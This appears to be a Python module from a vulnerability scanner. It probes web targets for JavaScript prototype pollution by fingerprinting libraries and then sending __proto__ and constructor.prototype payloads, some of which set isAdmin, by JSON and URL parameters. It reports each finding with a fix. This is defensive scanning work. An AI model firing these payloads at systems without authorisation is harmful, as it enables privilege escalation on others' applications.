"""
原型链污染检测 POC (Prototype Pollution)
检测 JavaScript 原型链污染漏洞（NoSQL/NoSQL/Node.js）
"""
from modules.poc.base import BasePOC
from modules.poc.base import ScanResult
from core.config import SEVERITY_MEDIUM


class PrototypePollutionPOC(BasePOC):
    tags = ["nodejs", "prototype_pollution"]
    name = "原型链污染"
    severity = SEVERITY_MEDIUM
    category = "JavaScript安全"

    async def check(self):
        # 原型链污染通常通过 URL 参数或 JSON 注入
        pollution_payloads = [
            # JSON 格式
            '{"__proto__": {"isAdmin": true}}',
            '{"constructor": {"prototype": {"isAdmin": true}}}',
            '{"__proto__.isAdmin": true}',
            # URL 参数格式（jQuery 扩展攻击）
            "__proto__[isAdmin]=true",
            "constructor[prototype][isAdmin]=true",
            "__proto__.isAdmin=true",
        ]

        test_endpoints = [
            "/api/user", "/api/profile", "/api/settings",
            "/user", "/profile", "/settings",
            "/api/auth", "/login", "/register",
        ]

        # 检测目标是否使用可能受影响的 JS 框架
        try:
            root_resp = await self.http.get(f"{self.target.base_url}/")
            if not root_resp:
                return None

            body = root_resp.get("text", "").lower()

            # 检查是否使用易受影响的库
            vulnerable_libs = [
                "jquery", "lodash", "merge", "extend",
                "object-assign", "deep-extend", "merge-recursive",
                "node-forge", "json8-merge", "json-merge",
            ]

            using_vulnerable_lib = any(lib in body for lib in vulnerable_libs)

            if not using_vulnerable_lib:
                # 检查响应头
                headers_str = str(root_resp.get("headers", {})).lower()
                if "x-powered-by" in headers_str and "express" in headers_str:
                    using_vulnerable_lib = True

            if not using_vulnerable_lib:
                return None  # 目标不使用受影响技术，跳过

            # 尝试污染攻击
            for endpoint in test_endpoints[:3]:
                url = self._build_url(endpoint)
                for payload in pollution_payloads[:2]:
                    try:
                        # 尝试 JSON 污染
                        resp = await self.http.post(
                            url,
                            json={"__proto__": {"polluted": "true"}},
                            timeout=5,
                        )
                        if resp and "polluted" in resp.get("text", ""):
                            self.logger.add_result(ScanResult(
                                module="漏洞扫描",
                                name=self.name,
                                severity=self.severity,
                                target=url,
                                detail=f"原型链污染：{endpoint} 未过滤 __proto__ 参数",
                                evidence="提交 __proto__ 参数后响应中包含污染数据",
                                solution="使用 Object.create(null) 创建无原型对象，过滤 __proto__/constructor/prototype 参数"
                            ))
                            return True

                        # 尝试 URL 参数污染
                        resp2 = await self.http.get(
                            f"{url}?__proto__[polluted]=true",
                            timeout=5,
                        )
                        if resp2 and "polluted" in resp2.get("text", ""):
                            self.logger.add_result(ScanResult(
                                module="漏洞扫描",
                                name=self.name,
                                severity=self.severity,
                                target=url,
                                detail=f"原型链污染（URL参数）：{endpoint}",
                                evidence="URL参数 __proto__[polluted]=true 未被过滤",
                                solution="过滤 __proto__/constructor/prototype 参数，使用安全合并函数"
                            ))
                            return True

                    except Exception:
                        continue

        except Exception:
            pass

        return None